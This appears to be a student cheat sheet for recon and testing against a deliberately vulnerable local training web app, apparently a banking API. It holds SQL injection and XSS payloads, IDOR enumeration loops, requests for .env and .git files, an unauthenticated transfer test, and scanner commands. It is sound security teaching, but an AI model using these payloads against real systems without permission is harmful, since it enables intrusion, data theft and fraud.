# Reconnaissance Commands Cheat Sheet

## 🔍 Quick Reference for Students

---

## Basic Discovery

### Check Standard Files
```bash
# Robots.txt - Often reveals hidden paths
curl http://localhost:3000/robots.txt

# Sitemap - Lists all pages
curl http://localhost:3000/sitemap.xml

# Check for exposed git repo
curl http://localhost:3000/.git/config
```

### HTTP Header Analysis
```bash
# View all response headers
curl -I http://localhost:3000

# Look for X- headers that might reveal info
curl -v http://localhost:3000 2>&1 | grep -i "x-"
```

---

## API Testing

### User Enumeration
```bash
# List all users (if endpoint exists without auth)
curl http://localhost:3000/api/v1/users

# Try accessing specific user by ID (IDOR test)
curl http://localhost:3000/api/v1/users/1
curl http://localhost:3000/api/v1/users/2
curl http://localhost:3000/api/v1/users/3
```

### Debug Endpoints
```bash
# Common debug/info endpoints to try
curl http://localhost:3000/api/v1/debug
curl http://localhost:3000/api/debug
curl http://localhost:3000/debug
curl http://localhost:3000/api/version
curl http://localhost:3000/api/v1/info
```

### Balance/Account Testing (IDOR)
```bash
# Try accessing other users' balances
curl http://localhost:3000/api/v1/balance/1
curl http://localhost:3000/api/v1/balance/2
curl http://localhost:3000/api/v1/balance/3
```

### Transaction Enumeration
```bash
# Try getting all transactions
curl http://localhost:3000/api/v1/transactions
curl http://localhost:3000/api/v1/transactions/1
```

---

## Authentication Testing

### Login Testing
```bash
# Normal login
curl -X POST http://localhost:3000/api/v1/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}'

# SQL Injection attempt
curl -X POST http://localhost:3000/api/v1/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin'\'' OR '\''1'\''='\''1","password":"anything"}'

# Username enumeration test (valid user, wrong password)
curl -X POST http://localhost:3000/api/v1/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"wrongpassword"}'

# Invalid username test
curl -X POST http://localhost:3000/api/v1/login \
  -H "Content-Type: application/json" \
  -d '{"username":"nonexistent","password":"test"}'
```

---

## Advanced Testing

### Money Transfer (CSRF/Auth bypass test)
```bash
# Try transferring money without authentication
curl -X POST http://localhost:3000/api/v1/transfer \
  -H "Content-Type: application/json" \
  -d '{"fromUserId":2,"toUserId":3,"amount":100}'
```

### Search Endpoint (Injection testing)
```bash
# Normal search
curl "http://localhost:3000/api/v1/search?q=john"

# Test for injection
curl "http://localhost:3000/api/v1/search?q=john'--"
```

### Internal API Discovery
```bash
# Try common internal endpoints
curl http://localhost:3000/api/internal/admin
curl http://localhost:3000/api/internal/backup
curl http://localhost:3000/api/internal/users
curl http://localhost:3000/api/internal/config
```

---

## Directory/Page Discovery

### Common Hidden Pages
```bash
# Admin panels
curl http://localhost:3000/admin
curl http://localhost:3000/admin-panel
curl http://localhost:3000/admin-secret-panel-2024
curl http://localhost:3000/administrator

# Backup/Config pages
curl http://localhost:3000/backup
curl http://localhost:3000/config
curl http://localhost:3000/phpinfo.php
curl http://localhost:3000/info.php

# Development files
curl http://localhost:3000/.env
curl http://localhost:3000/config.json
curl http://localhost:3000/.git/HEAD
```

### Using dirb (if installed)
```bash
# Basic directory bruteforce
dirb http://localhost:3000 /usr/share/dirb/wordlists/common.txt

# With extensions
dirb http://localhost:3000 -X .html,.php,.json
```

### Using gobuster (if installed)
```bash
# Directory enumeration
gobuster dir -u http://localhost:3000 -w /usr/share/wordlists/dirb/common.txt

# API endpoint discovery
gobuster dir -u http://localhost:3000/api -w /usr/share/wordlists/dirb/common.txt
```

---

## Browser-Based Testing

### JavaScript Console Commands
```javascript
// List all users
fetch('/api/v1/users').then(r => r.json()).then(console.log)

// Get debug info
fetch('/api/v1/debug').then(r => r.json()).then(console.log)

// View specific user
fetch('/api/v1/users/1').then(r => r.json()).then(console.log)

// Check balance
fetch('/api/v1/balance/1').then(r => r.json()).then(console.log)

// Use the built-in API helper
api.getAllUsers().then(console.log)
api.getDebugInfo().then(console.log)
```

---

## Network Scanning

### Port Scanning (if nmap installed)
```bash
# Basic port scan
nmap -p 3000-3010 localhost

# Service detection
nmap -sV -p 3000 localhost
```

### Check what's listening
```bash
# macOS/Linux
lsof -i :3000

# See all Node processes
ps aux | grep node
```

---

## Information Gathering

### View Page Source
- Right-click → "View Page Source"
- Look for HTML comments with `<!--`
- Search for keywords: password, api, admin, secret, key

### Check Network Traffic
1. Open Developer Tools (F12)
2. Go to Network tab
3. Interact with the site
4. Look at:
   - Request headers
   - Response headers
   - API calls
   - Data being sent

### Check Console Messages
1. Open Developer Tools (F12)
2. Go to Console tab
3. Look for:
   - Error messages
   - Debug logs
   - Exposed functions
   - API hints

---

## Security Tools

### Using Burp Suite
1. Configure browser to use Burp proxy (127.0.0.1:8080)
2. Intercept requests
3. Modify parameters
4. Test for vulnerabilities
5. Use Intruder for fuzzing

### Using OWASP ZAP
1. Start ZAP
2. Enter target: http://localhost:3000
3. Run automated scan
4. Review findings
5. Manual exploration

### Using nikto
```bash
# Basic vulnerability scan
nikto -h http://localhost:3000

# With more tests
nikto -h http://localhost:3000 -Tuning 9
```

---

## Common Vulnerability Tests

### IDOR (Insecure Direct Object Reference)
```bash
# Try accessing resources with different IDs
for i in {1..10}; do
  curl http://localhost:3000/api/v1/users/$i
done
```

### SQL Injection Payloads
```bash
# Various SQL injection attempts
' OR '1'='1
' OR 1=1--
admin'--
' UNION SELECT NULL--
```

### XSS Testing (if search/input exists)
```html
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
```

---

## Tips & Best Practices

### 1. Start Simple
- Check robots.txt and sitemap.xml first
- Look at HTTP headers
- View page source

### 2. Be Systematic
- Document everything you find
- Take screenshots
- Save command outputs
- Note all URLs discovered

### 3. Test Incrementally
- Try IDs from 1-10
- Test common filenames
- Check for API version numbers (v1, v2, etc.)

### 4. Look for Patterns
- If `/api/v1/users` exists, try `/api/v1/accounts`, `/api/v1/transactions`
- If `/admin` doesn't work, try `/admin-panel`, `/administrator`

### 5. Read Everything
- Error messages often reveal information
- Stack traces show file paths and versions
- Comments in source code reveal secrets

---

## Common Mistakes to Avoid

❌ Not checking robots.txt and sitemap.xml first
❌ Only testing visible features
❌ Not trying different IDs for IDOR
❌ Ignoring HTTP headers
❌ Not reading the page source
❌ Testing too fast (might trigger rate limiting in real apps)
❌ Not documenting findings

---

## Remember

🎯 This is a **training environment** - vulnerabilities are intentional
📝 **Document everything** you find with proof-of-concept
🤝 **Work collaboratively** but explore independently
⚖️ **Never test** on real systems without permission
🔒 **Responsible disclosure** is part of ethical hacking

---

## Quick Win Checklist

- [ ] Checked robots.txt
- [ ] Viewed sitemap.xml
- [ ] Analyzed HTTP headers
- [ ] Found hidden admin panel
- [ ] Listed all users via API
- [ ] Found debug endpoint
- [ ] Tested IDOR on user IDs
- [ ] Attempted SQL injection
- [ ] Found exposed credentials
- [ ] Documented 10+ vulnerabilities

---

**Good luck with your reconnaissance! 🔍**
